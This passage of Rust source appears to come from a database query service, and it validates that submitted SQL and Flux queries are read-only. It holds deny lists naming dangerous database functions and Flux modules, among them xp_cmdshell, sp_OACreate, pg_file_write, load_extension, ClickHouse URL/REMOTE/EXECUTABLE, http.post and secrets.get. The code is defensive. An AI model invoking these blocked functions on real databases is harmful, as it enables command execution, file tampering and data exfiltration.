            | "PG_ADVISORY_UNLOCK_SHARED"
            | "PG_ADVISORY_UNLOCK_ALL"
            | "PG_FILE_WRITE"
            | "PG_FILE_UNLINK"
            | "PG_FILE_RENAME"
            | "PG_START_BACKUP"
            | "PG_STOP_BACKUP"
            | "PG_BACKUP_START"
            | "PG_BACKUP_STOP"
            | "SET_CONFIG"
            | "LO_UNLINK"
            | "DBLINK_DISCONNECT"
            | "DBLINK_CLOSE"
            | "DBLINK_FETCH"
            | "QUERY_TO_XML"
            | "QUERY_TO_XMLSCHEMA"
            | "QUERY_TO_XML_AND_XMLSCHEMA"
            | "RANDOMBLOB"
            | "ZEROBLOB"
            | "LOAD_EXTENSION"
            | "FTS3_TOKENIZER"
            | "OPENROWSET"
            | "OPENDATASOURCE"
            | "OPENQUERY"
            | "OPENXML"
            | "XP_CMDSHELL"
            | "XP_DIRTREE"
            | "XP_FILEEXIST"
            | "SP_EXECUTESQL"
            | "SP_OACREATE"
            | "SP_CONFIGURE"
            // ClickHouse / HTTP-SQL external table & SSRF/file functions (DEF-DATA-05)
            | "URL"
            | "URLCLUSTER"
            | "REMOTE"
            | "REMOTE_SECURE"
            | "REMOTESECURE"
            | "CLUSTER"
            | "CLUSTERALLREPLICAS"
            | "FILE"
            | "FILECLUSTER"
            | "HDFS"
            | "HDFSCLUSTER"
            | "S3"
            | "S3CLUSTER"
            | "GCS"
            | "JDBC"
            | "ODBC"
            | "MYSQL"
            | "POSTGRESQL"
            | "AZUREBLOBSTORAGE"
            | "AZUREBLOBSTORAGECLUSTER"
            | "INPUT"
            | "EXECUTABLE"
            | "EXECUTABLEPOOL"
            | "DICTIONARY"
            | "COSN"
            | "OSS"
            | "HIVE"
            | "ICEBERG"
            | "ICEBERGS3"
            | "ICEBERGAZURE"
            | "ICEBERGHDFS"
            | "DELTALAKE"
            | "DELTALAKES3"
            | "HUDI"
            | "PAIMON"
            | "MONGODB"
            | "REDIS"
            | "SQLITE"
    )
}

pub(crate) fn validate_readonly_sql(sql: &str, dialect: SqlDialect) -> Result<(), ApiError> {
    let mut tokens = Vec::new();
    let bytes = sql.as_bytes();
    let mut i = 0usize;

    while i < bytes.len() {
        let ch = bytes[i];
        if ch.is_ascii_whitespace() {
            i += 1;
            continue;
        }
        // Line comment -- ... (MySQL requires whitespace/control/EOF after --; or MySQL # ...)
        if is_sql_line_comment(bytes, i, dialect) {
            i += if ch == b'#' { 1 } else { 2 };
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            if i < bytes.len() && bytes[i] == b'\n' {
                i += 1;
            }
            continue;
        }
        // Block comment (reject MySQL executable /*! ... */; nested in Postgres/MSSQL/InfluxSql)
        if ch == b'/' && bytes.get(i + 1) == Some(&b'*') {
            if bytes.get(i + 2) == Some(&b'!') {
                return Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"));
            }
            i += 2;
            let mut depth = 1usize;
            while i + 1 < bytes.len() {
                if matches!(
                    dialect,
                    SqlDialect::Postgres | SqlDialect::Mssql | SqlDialect::InfluxSql
                ) && bytes[i] == b'/'
                    && bytes[i + 1] == b'*'
                {
                    if bytes.get(i + 2) == Some(&b'!') {
                        return Err(ApiError::Invalid("安全策略拒绝执行 MySQL 条件注释 SQL"));
                    }
                    depth += 1;
                    i += 2;
                    continue;
                }
                if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                    depth -= 1;
                    i += 2;
                    if depth == 0 {
                        break;
                    }
                    continue;
                }
                i += 1;
            }
            if depth != 0 {
                return Err(ApiError::Invalid("SQL 块注释未闭合"));
            }
            continue;
        }
        // PostgreSQL & InfluxDB v3 (DataFusion) dollar-quoted string literal $$...$$ / $tag$...$tag$
        if matches!(dialect, SqlDialect::Postgres | SqlDialect::InfluxSql)
            && ch == b'$'
            && let Some(end) = find_pg_dollar_quote_end(bytes, i)?
        {
            tokens.push(SqlToken::Other);
            i = end;
            continue;
        }
        // Quoted strings / identifiers (and PostgreSQL E'...' escape string; bracketed only in MSSQL/SQLite)
        let is_pg_escape = is_pg_escape_string_start(bytes, i, dialect);
        if is_pg_escape
            || matches!(ch, b'\'' | b'"' | b'`')
            || (ch == b'[' && matches!(dialect, SqlDialect::Mssql | SqlDialect::Sqlite))
        {
            let is_quoted_ident = ch == b'`'
                || (ch == b'"' && dialect != SqlDialect::Mysql)
                || (ch == b'[' && matches!(dialect, SqlDialect::Mssql | SqlDialect::Sqlite));
            let close = if is_pg_escape || ch == b'\'' {
                b'\''
            } else if ch == b'[' {
                b']'
            } else {
                ch
            };
            let allow_backslash_escape =
                (matches!(ch, b'\'' | b'"') && dialect == SqlDialect::Mysql) || is_pg_escape;
            let allow_doubled_close = close != b']' || dialect == SqlDialect::Mssql;
            i += if is_pg_escape { 2 } else { 1 };
            let mut ident_buf = if is_quoted_ident {
                Some(String::new())
            } else {
                None
            };
            let mut closed = false;
            while i < bytes.len() {
                if allow_backslash_escape
                    && bytes[i] == b'\\'
                    && i + 1 < bytes.len()
                    && let Some(c) = sql[i + 1..].chars().next()
                {
                    if let Some(buf) = ident_buf.as_mut() {
                        buf.push(c);
                    }
                    i += 1 + c.len_utf8();
                    continue;
                }
                if bytes[i] == close {
                    if allow_doubled_close && bytes.get(i + 1) == Some(&close) {
                        if let Some(buf) = ident_buf.as_mut() {
                            buf.push(char::from(close));
                        }
                        i += 2;
                        continue;
                    }
                    i += 1;
                    closed = true;
                    break;
                }
                if let Some(c) = sql[i..].chars().next() {
                    if let Some(buf) = ident_buf.as_mut() {
                        buf.push(c);
                    }
                    i += c.len_utf8();
                } else {
                    i += 1;
                }
            }
            if !closed {
                return Err(ApiError::Invalid("SQL 引号未闭合"));
            }
            if let Some(ident) = ident_buf {
                tokens.push(SqlToken::QuotedIdent(ident.to_ascii_uppercase()));
            } else {
                tokens.push(SqlToken::Other);
            }
            continue;
        }
        if ch == b';' {
            tokens.push(SqlToken::Semicolon);
            i += 1;
            continue;
        }
        if ch == b'(' {
            tokens.push(SqlToken::LParen);
            i += 1;
            continue;
        }
        let is_ident_start = if matches!(dialect, SqlDialect::Postgres | SqlDialect::InfluxSql) {
            is_pg_ident_start(ch)
        } else {
            ch.is_ascii_alphabetic() || ch == b'_'
        };
        if is_ident_start {
            let start = i;
            i += 1;
            while i < bytes.len()
                && if matches!(dialect, SqlDialect::Postgres | SqlDialect::InfluxSql) {
                    is_pg_ident_cont(bytes[i], true)
                } else {
                    bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_'
                }
            {
                i += 1;
            }
            tokens.push(SqlToken::Word(sql[start..i].to_ascii_uppercase()));
            continue;
        }
        tokens.push(SqlToken::Other);
        i += 1;
    }

    // Strip at most one trailing semicolon
    if matches!(tokens.last(), Some(SqlToken::Semicolon)) {
        tokens.pop();
    }
    if tokens.is_empty() {
        return Err(ApiError::Invalid("请输入有效的只读 SQL 查询语句"));
    }
    if tokens.iter().any(|t| matches!(t, SqlToken::Semicolon)) {
        return Err(ApiError::Invalid(
            "仅允许执行单条只读 SQL 查询，禁止多语句执行",
        ));
    }

    match &tokens[0] {
        SqlToken::Word(w)
            if matches!(w.as_str(), "SELECT" | "WITH" | "SHOW" | "DESCRIBE" | "DESC")
                || (dialect != SqlDialect::HttpSql && w.as_str() == "EXPLAIN") => {}
        _ => {
            return Err(ApiError::Invalid(if dialect == SqlDialect::HttpSql {
                "仅支持只读查询语句（SELECT / WITH / SHOW / DESCRIBE）"
            } else {
                "仅支持只读查询语句（SELECT / WITH / SHOW / DESCRIBE / EXPLAIN）"
            }));
        }
    }

    for (idx, tok) in tokens.iter().enumerate() {
        let (word, is_quoted_ident) = match tok {
            SqlToken::Word(w) => (w.as_str(), false),
            SqlToken::QuotedIdent(w) => (w.as_str(), true),
            _ => continue,
        };
        if matches!(tokens.get(idx + 1), Some(SqlToken::LParen)) && is_blocked_sql_function(word) {
            return Err(ApiError::InvalidDetail(format!(
                "安全策略拒绝执行受限 SQL 函数: {word}"
            )));
        }
        if is_quoted_ident {
            continue;
        }
        if word == "REPLACE" && matches!(tokens.get(idx + 1), Some(SqlToken::LParen)) {
            continue;
        }
        let is_mssql_batch_keyword = dialect == SqlDialect::Mssql
            && matches!(
                word,
                "DISABLE"
                    | "ENABLE"
                    | "OPEN"
                    | "CLOSE"
                    | "BEGIN"
                    | "COMMIT"
                    | "ROLLBACK"
                    | "SAVE"
                    | "RAISERROR"
                    | "THROW"
            );
        let is_http_sql_extra_keyword = dialect == SqlDialect::HttpSql
            && matches!(
                word,
                "SYSTEM" | "EXPLAIN" | "OPTIMIZE" | "EXCHANGE" | "RENAME"
            );
        if is_mssql_batch_keyword
            || is_http_sql_extra_keyword
            || matches!(
                word,
                "DROP"
                    | "DELETE"
                    | "TRUNCATE"
                    | "ALTER"
                    | "INSERT"
                    | "UPDATE"
                    | "CREATE"
                    | "REPLACE"
                    | "GRANT"
                    | "REVOKE"
                    | "DENY"
                    | "CALL"
                    | "EXEC"
                    | "EXECUTE"
                    | "MERGE"
                    | "UPSERT"
                    | "COPY"
                    | "ATTACH"
                    | "DETACH"
                    | "VACUUM"
                    | "REINDEX"
                    | "CHECKPOINT"
                    | "LOAD"
                    | "OUTFILE"
                    | "DUMPFILE"
                    | "INTO"
                    | "SET"
                    | "USE"
                    | "LOCK"
                    | "UNLOCK"
                    | "KILL"
                    | "SHUTDOWN"
                    | "HANDLER"
                    | "PREPARE"
                    | "DEALLOCATE"
                    | "DO"
                    | "PRAGMA"
                    | "WAITFOR"
                    | "DBCC"
                    | "BACKUP"
                    | "RESTORE"
                    | "RECONFIGURE"
                    | "BULK"
                    | "WRITETEXT"
                    | "UPDATETEXT"
                    | "RECEIVE"
                    | "WHILE"
            )
        {
            return Err(ApiError::InvalidDetail(format!(
                "安全策略拒绝执行非只读 SQL 关键字: {word}"
            )));
        }
    }

    Ok(())
}

fn skip_flux_regex_literal(src: &str, open_slash_idx: usize) -> Result<usize, ApiError> {
    let bytes = src.as_bytes();
    let mut k = open_slash_idx + 1;
    while k < bytes.len() {
        let b = bytes[k];
        if b == b'\n' || b == b'\r' {
            return Err(ApiError::Invalid("Flux 正则字面量未闭合"));
        }
        if b == b'\\' {
            if k + 1 >= bytes.len() || matches!(bytes[k + 1], b'\n' | b'\r') {
                return Err(ApiError::Invalid("Flux 正则字面量未闭合"));
            }
            if let Some(c) = src[k + 1..].chars().next() {
                k += 1 + c.len_utf8();
                continue;
            }
        }
        if b == b'/' {
            return Ok(k + 1);
        }
        if let Some(c) = src[k..].chars().next() {
            k += c.len_utf8();
        } else {
            break;
        }
    }
    Err(ApiError::Invalid("Flux 正则字面量未闭合"))
}

fn is_flux_regex_prefix_keyword(raw_ident: &str) -> bool {
    matches!(
        raw_ident,
        "and" | "or" | "not" | "exists" | "if" | "return" | "then" | "else"
    )
}

pub(crate) fn prepare_flux_query(
    raw_flux: &str,
    params: &HashMap<String, String>,
) -> Result<String, ApiError> {
    validate_readonly_flux(raw_flux)?;
    let mut out = String::with_capacity(raw_flux.len());
    let bytes = raw_flux.as_bytes();
    let mut i = 0usize;
    let mut can_start_regex = true;

    while i < bytes.len() {
        let ch = bytes[i];
        if ch.is_ascii_whitespace() {
            if ch == b'\n' {
                can_start_regex = true;
            }
            out.push(char::from(ch));
            i += 1;
            continue;
        }
        if ch == b'/' && bytes.get(i + 1) == Some(&b'/') {
            let start = i;
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            out.push_str(&raw_flux[start..i]);
            continue;
        }
        if ch == b'/' && can_start_regex {
            let end = skip_flux_regex_literal(raw_flux, i)?;
            out.push_str(&raw_flux[i..end]);
            i = end;
            can_start_regex = false;
            continue;
        }
        if ch == b'"' {
            let start = i;
            let is_triple = bytes.get(i..i + 3) == Some(b"\"\"\"");
            i += if is_triple { 3 } else { 1 };
            let mut in_buf = String::new();
            let mut has_placeholder = false;
            let mut closed = false;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    in_buf.push('\\');
                    let next_ch = raw_flux[i + 1..].chars().next();
                    if let Some(c) = next_ch {
                        in_buf.push(c);
                        i += 1 + c.len_utf8();
                        continue;
                    }
                }
                if bytes[i] == b'$' && bytes.get(i + 1) == Some(&b'{') {
                    let expr_end = scan_flux_interpolation_end(raw_flux, i + 2)?;
                    in_buf.push_str(&raw_flux[i..=expr_end]);
                    i = expr_end + 1;
                    continue;
                }
                if is_triple {
                    if bytes.get(i..i + 4) == Some(b"\"\"\"\"") {
                        in_buf.push('"');
                        i += 1;
                        continue;
                    }
                    if bytes.get(i..i + 3) == Some(b"\"\"\"") {
                        i += 3;
                        closed = true;
                        break;
                    }
                } else if bytes[i] == b'"' {
                    i += 1;
                    closed = true;
                    break;
                }
                if bytes[i] == b'{'
                    && let Some(rel_end) = raw_flux[i + 1..].find('}')
                {
                    let inner = &raw_flux[i + 1..i + 1 + rel_end];
                    if let Some((name, default)) = parse_placeholder(inner) {
                        has_placeholder = true;
                        let val = resolve_param_value(params, name, default);
                        for c in val.chars() {
                            match c {
                                '\\' => in_buf.push_str("\\\\"),
                                '"' => in_buf.push_str("\\\""),
                                '$' => in_buf.push_str("\\$"),
                                '\n' => in_buf.push_str("\\n"),
                                '\r' => in_buf.push_str("\\r"),
                                other => in_buf.push(other),
                            }
                        }
                        i = i + 1 + rel_end + 1;
                        continue;
                    }
                }
                if let Some(c) = raw_flux[i..].chars().next() {
                    in_buf.push(c);
                    i += c.len_utf8();
                } else {
                    break;
                }
            }
            if !closed {
                return Err(ApiError::Invalid("Flux 字符串引号未闭合"));
            }
            if has_placeholder {
                let delim = if is_triple { "\"\"\"" } else { "\"" };
                out.push_str(delim);
                out.push_str(&in_buf);
                out.push_str(delim);
            } else {
                out.push_str(&raw_flux[start..i]);
            }
            can_start_regex = false;
            continue;
        }
        if ch == b'{'
            && let Some(rel_end) = raw_flux[i + 1..].find('}')
        {
            let inner = &raw_flux[i + 1..i + 1 + rel_end];
            if let Some((name, default)) = parse_placeholder(inner) {
                let val = resolve_param_value(params, name, default).trim();
                match parse_scalar_bind_value(val) {
                    SqlBindValue::Int(n) => out.push_str(&n.to_string()),
                    SqlBindValue::Float(f) => out.push_str(&f.to_string()),
                    SqlBindValue::Bool(b) => out.push_str(if b { "true" } else { "false" }),
                    SqlBindValue::Text(t) => {
                        // Allow safe duration literal like -1h, 10m, 7d, 30s
                        if is_safe_flux_duration(&t) {
                            out.push_str(&t);
                        } else {
                            out.push('"');
                            for c in t.chars() {
                                match c {
                                    '\\' => out.push_str("\\\\"),
                                    '"' => out.push_str("\\\""),
                                    '$' => out.push_str("\\$"),
                                    '\n' => out.push_str("\\n"),
                                    '\r' => out.push_str("\\r"),
                                    other => out.push(other),
                                }
                            }
                            out.push('"');
                        }
                    }
                }
                i = i + 1 + rel_end + 1;
                can_start_regex = false;
                continue;
            }
        }
        if (ch == b'=' && matches!(bytes.get(i + 1), Some(b'=' | b'>' | b'~')))
            || (ch == b'!' && matches!(bytes.get(i + 1), Some(b'=' | b'~')))
            || (matches!(ch, b'<' | b'>') && bytes.get(i + 1) == Some(&b'='))
            || (ch == b'|' && bytes.get(i + 1) == Some(&b'>'))
        {
            out.push_str(&raw_flux[i..i + 2]);
            i += 2;
            can_start_regex = true;
            continue;
        }
        if ch.is_ascii_digit() {
            let start = i;
            while i < bytes.len() && bytes[i].is_ascii_digit() {
                i += 1;
            }
            out.push_str(&raw_flux[start..i]);
            can_start_regex = false;
            continue;
        }
        if ch.is_ascii_alphabetic() || ch == b'_' {
            let start = i;
            i += 1;
            while i < bytes.len() && (bytes[i].is_ascii_alphanumeric() || bytes[i] == b'_') {
                i += 1;
            }
            let ident = &raw_flux[start..i];
            out.push_str(ident);
            can_start_regex = is_flux_regex_prefix_keyword(ident);
            continue;
        }
        if let Some(c) = raw_flux[i..].chars().next() {
            out.push(c);
            i += c.len_utf8();
            can_start_regex = matches!(
                ch,
                b'(' | b'['
                    | b'{'
                    | b','
                    | b':'
                    | b'='
                    | b'+'
                    | b'-'
                    | b'*'
                    | b'/'
                    | b'%'
                    | b'<'
                    | b'>'
                    | b';'
                    | b'!'
                    | b'&'
                    | b'|'
                    | b'^'
                    | b'?'
            );
        } else {
            break;
        }
    }

    validate_readonly_flux(&out)?;
    Ok(out)
}

fn is_safe_flux_duration(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }
    let body = trimmed.strip_prefix('-').unwrap_or(trimmed);
    !body.is_empty()
        && body.bytes().all(|b| {
            b.is_ascii_digit() || matches!(b, b'n' | b'u' | b'm' | b's' | b'h' | b'd' | b'w' | b'y')
        })
        && body.bytes().next().is_some_and(|b| b.is_ascii_digit())
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum FluxToken {
    Ident(String),
    StringLit {
        value: String,
        has_escape_or_interp: bool,
    },
    Dot,
    LParen,
    Eq,
    Colon,
    Other,
}

fn is_forbidden_flux_package(pkg: &str) -> bool {
    let norm = pkg.trim().trim_matches('/').to_ascii_lowercase();
    let segments: Vec<&str> = norm.split('/').filter(|s| !s.is_empty()).collect();
    if segments.iter().any(|&seg| {
        matches!(
            seg,
            "http"
                | "requests"
                | "sql"
                | "experimental"
                | "secrets"
                | "tasks"
                | "monitor"
                | "contrib"
                | "socket"
                | "slack"
                | "pagerduty"
                | "discord"
                | "telegram"
                | "pushbullet"
                | "sensu"
                | "victorops"
                | "opsgenie"
                | "servicenow"
                | "teams"
        )
    }) {
        return true;
    }
    if segments.contains(&"influxdb") {
        return !matches!(
            segments.as_slice(),
            ["influxdata", "influxdb", "schema"] | ["influxdata", "influxdb", "v1"]
        );
    }
    false
}

fn skip_flux_string_bounds(src: &str, open_quote_idx: usize) -> Result<usize, ApiError> {
    let bytes = src.as_bytes();
    let is_triple = bytes.get(open_quote_idx..open_quote_idx + 3) == Some(b"\"\"\"");
    let mut k = open_quote_idx + if is_triple { 3 } else { 1 };
    while k < bytes.len() {
        if bytes[k] == b'\\'
            && k + 1 < bytes.len()
            && let Some(c) = src[k + 1..].chars().next()
        {
            k += 1 + c.len_utf8();
            continue;
        }
        if bytes[k] == b'$' && bytes.get(k + 1) == Some(&b'{') {
            let end = scan_flux_interpolation_end(src, k + 2)?;
            k = end + 1;
            continue;
        }
        if is_triple {
            if bytes.get(k..k + 4) == Some(b"\"\"\"\"") {
                k += 1;
                continue;
            }
            if bytes.get(k..k + 3) == Some(b"\"\"\"") {
                return Ok(k + 3);
            }
        } else if bytes[k] == b'"' {
            return Ok(k + 1);
        }
        if let Some(c) = src[k..].chars().next() {
            k += c.len_utf8();
        } else {
            break;
        }
    }
    Err(ApiError::Invalid("Flux 字符串引号未闭合"))
}

fn scan_flux_interpolation_end(src: &str, expr_start: usize) -> Result<usize, ApiError> {
    let bytes = src.as_bytes();
    let mut j = expr_start;
    let mut brace_depth = 1usize;
    let mut can_start_regex = true;
    while j < bytes.len() {
        let ch = bytes[j];
        if ch.is_ascii_whitespace() {
            if ch == b'\n' {
                can_start_regex = true;
            }
            j += 1;
            continue;
        }
        if ch == b'\\'
            && j + 1 < bytes.len()
            && let Some(c) = src[j + 1..].chars().next()
        {
            j += 1 + c.len_utf8();
            continue;
        }
        if ch == b'"' {
            j = skip_flux_string_bounds(src, j)?;
            can_start_regex = false;
            continue;
        }
        if ch == b'/' && bytes.get(j + 1) == Some(&b'/') {
            j += 2;
            while j < bytes.len() && bytes[j] != b'\n' {
                j += 1;
            }
            continue;
        }
        if ch == b'/' && can_start_regex {
            j = skip_flux_regex_literal(src, j)?;
            can_start_regex = false;
            continue;
        }
        if ch == b'{' {
            brace_depth += 1;
            j += 1;
            can_start_regex = true;
            continue;
        }
        if ch == b'}' {
            brace_depth -= 1;
            if brace_depth == 0 {
                return Ok(j);
            }
            j += 1;
            can_start_regex = false;
            continue;
        }
        if (ch == b'=' && matches!(bytes.get(j + 1), Some(b'=' | b'>' | b'~')))
            || (ch == b'!' && matches!(bytes.get(j + 1), Some(b'=' | b'~')))
            || (matches!(ch, b'<' | b'>') && bytes.get(j + 1) == Some(&b'='))
            || (ch == b'|' && bytes.get(j + 1) == Some(&b'>'))
        {
            j += 2;
            can_start_regex = true;
            continue;
        }
        if ch.is_ascii_digit() {
            while j < bytes.len() && bytes[j].is_ascii_digit() {
                j += 1;
            }
            can_start_regex = false;
            continue;
        }
        if ch.is_ascii_alphabetic() || ch == b'_' {
            let start = j;
            j += 1;
            while j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_') {
                j += 1;
            }
            can_start_regex = is_flux_regex_prefix_keyword(&src[start..j]);
            continue;
        }
        if let Some(c) = src[j..].chars().next() {
            j += c.len_utf8();
            can_start_regex = matches!(
                ch,
                b'(' | b'['
                    | b','
                    | b':'
                    | b'='
                    | b'+'
                    | b'-'
                    | b'*'
                    | b'/'
                    | b'%'
                    | b'<'
                    | b'>'
                    | b';'
                    | b'!'
                    | b'&'
                    | b'|'
                    | b'^'
                    | b'?'
            );
        } else {
            break;
        }
    }
    Err(ApiError::Invalid("Flux 字符串插值未闭合"))
}

fn flush_flux_hex_bytes(raw_hex_bytes: &mut Vec<u8>, out: &mut String) {
    if !raw_hex_bytes.is_empty() {
        out.push_str(&String::from_utf8_lossy(raw_hex_bytes));
        raw_hex_bytes.clear();
    }
}

fn validate_flux_tokens(tokens: &[FluxToken]) -> Result<(), ApiError> {
    for (idx, tok) in tokens.iter().enumerate() {
        match tok {
            FluxToken::Ident(word) if word == "import" => {
                let pkg = match (tokens.get(idx + 1), tokens.get(idx + 2)) {
                    (
                        Some(FluxToken::StringLit {
                            value,
                            has_escape_or_interp,
                        }),
                        _,
                    ) => Some((value.as_str(), *has_escape_or_interp)),
                    (
                        Some(FluxToken::Ident(_)),
                        Some(FluxToken::StringLit {
                            value,
                            has_escape_or_interp,
                        }),
                    ) => Some((value.as_str(), *has_escape_or_interp)),
                    _ => None,
                };
                if let Some((pkg_path, has_escape_or_interp)) = pkg {
                    if is_forbidden_flux_package(pkg_path) {
                        return Err(ApiError::InvalidDetail(format!(
                            "安全策略拒绝导入非只读 Flux 包: {pkg_path}"
                        )));
                    }
                    if has_escape_or_interp {
                        return Err(ApiError::Invalid(
                            "安全策略拒绝在 Flux import 路径中使用转义或插值",
                        ));
                    }
                }
            }
            FluxToken::Ident(word) if word == "to" => {
                let is_record_field = idx > 0
                    && matches!(tokens.get(idx - 1), Some(FluxToken::Dot))
                    && !matches!(tokens.get(idx + 1), Some(FluxToken::LParen));
                let is_record_key = matches!(tokens.get(idx + 1), Some(FluxToken::Colon));
                if !is_record_field && !is_record_key {
                    return Err(ApiError::InvalidDetail(
                        "安全策略拒绝执行非只读 Flux 操作: to".to_owned(),
                    ));
                }
            }
            FluxToken::Ident(word) if word == "wideto" => {
                let is_record_key = matches!(tokens.get(idx + 1), Some(FluxToken::Colon));
                if !is_record_key {
                    return Err(ApiError::InvalidDetail(
                        "安全策略拒绝执行非只读 Flux 操作: wideTo".to_owned(),
                    ));
                }
            }
            FluxToken::Ident(word)
                if matches!(word.as_str(), "experimental" | "sql" | "influxdb")
                    && matches!(tokens.get(idx + 1), Some(FluxToken::Dot))
                    && matches!(
                        tokens.get(idx + 2),
                        Some(FluxToken::Ident(m)) if matches!(m.as_str(), "to" | "wideto")
                    ) =>
            {
                let method = match tokens.get(idx + 2) {
                    Some(FluxToken::Ident(m)) if m == "wideto" => "wideTo",
                    _ => "to",
                };
                return Err(ApiError::InvalidDetail(format!(
                    "安全策略拒绝执行非只读 Flux 操作: {word}.{method}"
                )));
            }
            FluxToken::Ident(word)
                if word == "monitor"
                    && matches!(tokens.get(idx + 1), Some(FluxToken::Dot))
                    && matches!(tokens.get(idx + 2), Some(FluxToken::Ident(m)) if m == "notify") =>
            {
                return Err(ApiError::InvalidDetail(
                    "安全策略拒绝执行非只读 Flux 操作: monitor.notify".to_owned(),
                ));
            }
            FluxToken::Ident(word)
                if word == "http" && matches!(tokens.get(idx + 1), Some(FluxToken::Dot)) =>
            {
                if let Some(FluxToken::Ident(method)) = tokens.get(idx + 2)
                    && matches!(
                        method.as_str(),
                        "post" | "get" | "put" | "delete" | "patch" | "basicauth" | "endpoint"
                    )
                {
                    return Err(ApiError::InvalidDetail(format!(
                        "安全策略拒绝执行非只读 Flux 操作: http.{method}"
                    )));
                }
            }
            FluxToken::Ident(word)
                if word == "requests" && matches!(tokens.get(idx + 1), Some(FluxToken::Dot)) =>
            {
                if let Some(FluxToken::Ident(method)) = tokens.get(idx + 2)
                    && matches!(
                        method.as_str(),
                        "post" | "get" | "do" | "put" | "delete" | "patch"
                    )
                {
                    return Err(ApiError::InvalidDetail(format!(
                        "安全策略拒绝执行非只读 Flux 操作: requests.{method}"
                    )));
                }
            }
            FluxToken::Ident(word)
                if word == "secrets"
                    && matches!(tokens.get(idx + 1), Some(FluxToken::Dot))
                    && matches!(tokens.get(idx + 2), Some(FluxToken::Ident(m)) if m == "get") =>
            {
                return Err(ApiError::InvalidDetail(
                    "安全策略拒绝执行非只读 Flux 操作: secrets.get".to_owned(),
                ));
            }
            FluxToken::Ident(word)
                if word == "tasks" && matches!(tokens.get(idx + 1), Some(FluxToken::Dot)) =>
            {
                return Err(ApiError::InvalidDetail(
                    "安全策略拒绝执行非只读 Flux 操作: tasks.".to_owned(),
                ));
            }
            FluxToken::Eq => {
                if let Some(FluxToken::Ident(rhs)) = tokens.get(idx + 1)
                    && matches!(
                        rhs.as_str(),
                        "http" | "requests" | "secrets" | "tasks" | "influxdb" | "monitor"
                    )
                {
                    return Err(ApiError::InvalidDetail(format!(
                        "安全策略拒绝引用非只读 Flux 模块: {rhs}"
                    )));
                }
            }
            _ => {}
        }
    }
    Ok(())
}

fn validate_flux_fragment(src: &str, depth: usize) -> Result<(), ApiError> {
    if depth > 16 {
        return Err(ApiError::Invalid("Flux 字符串插值嵌套层级过深"));
    }

    let bytes = src.as_bytes();
    let mut i = 0usize;
    let mut tokens = Vec::new();
    let mut interpolations = Vec::new();
    let mut can_start_regex = true;

    while i < bytes.len() {
        let ch = bytes[i];
        if ch.is_ascii_whitespace() {
            if ch == b'\n' {
                can_start_regex = true;
            }
            i += 1;
            continue;
        }
        // Line comment // ...
        if ch == b'/' && bytes.get(i + 1) == Some(&b'/') {
            i += 2;
            while i < bytes.len() && bytes[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        // Regexp literal /.../ (when '/' is in expression-start position)
        if ch == b'/' && can_start_regex {
            i = skip_flux_regex_literal(src, i)?;
            tokens.push(FluxToken::Other);
            can_start_regex = false;
            continue;
        }
        // String literal """...""" or "..." with escape decoding & ${...} interpolation extraction
        if ch == b'"' {
            let is_triple = bytes.get(i..i + 3) == Some(b"\"\"\"");
            i += if is_triple { 3 } else { 1 };
            let mut literal_buf = String::new();
            let mut raw_hex_bytes = Vec::new();
            let mut has_escape_or_interp = false;
            let mut closed = false;
            while i < bytes.len() {
                if bytes[i] == b'\\' && i + 1 < bytes.len() {
                    has_escape_or_interp = true;
                    match bytes[i + 1] {
                        b'x' if i + 4 <= bytes.len()
                            && let Some(hex) = src.get(i + 2..i + 4)
                            && let Ok(byte) = u8::from_str_radix(hex, 16) =>
                        {
                            raw_hex_bytes.push(byte);
                            i += 4;
                            continue;
                        }
                        b'u' if i + 6 <= bytes.len()
                            && let Some(hex) = src.get(i + 2..i + 6)
                            && let Ok(cp) = u32::from_str_radix(hex, 16)
                            && let Some(ch_decoded) = char::from_u32(cp) =>
                        {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push(ch_decoded);
                            i += 6;
                            continue;
                        }
                        b'U' if i + 10 <= bytes.len()
                            && let Some(hex) = src.get(i + 2..i + 10)
                            && let Ok(cp) = u32::from_str_radix(hex, 16)
                            && let Some(ch_decoded) = char::from_u32(cp) =>
                        {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push(ch_decoded);
                            i += 10;
                            continue;
                        }
                        b'\\' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('\\');
                            i += 2;
                            continue;
                        }
                        b'"' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('"');
                            i += 2;
                            continue;
                        }
                        b'/' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('/');
                            i += 2;
                            continue;
                        }
                        b'$' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('$');
                            i += 2;
                            continue;
                        }
                        b'n' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('\n');
                            i += 2;
                            continue;
                        }
                        b'r' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('\r');
                            i += 2;
                            continue;
                        }
                        b't' => {
                            flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                            literal_buf.push('\t');
                            i += 2;
                            continue;
                        }
                        _ => {
                            if let Some(c) = src[i + 1..].chars().next() {
                                flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                                literal_buf.push(c);
                                i += 1 + c.len_utf8();
                                continue;
                            }
                        }
                    }
                }
                if bytes[i] == b'$' && bytes.get(i + 1) == Some(&b'{') {
                    has_escape_or_interp = true;
                    flush_flux_hex_bytes(&mut raw_hex_bytes, &mut literal_buf);
                    let expr_start = i + 2;
                    let expr_end = scan_flux_interpolation_end(src, expr_start)?;
                    interpolations.push(&src[expr_start..expr_end]);
                    i = expr_end + 1;
                    continue;
                }
                if is_triple {
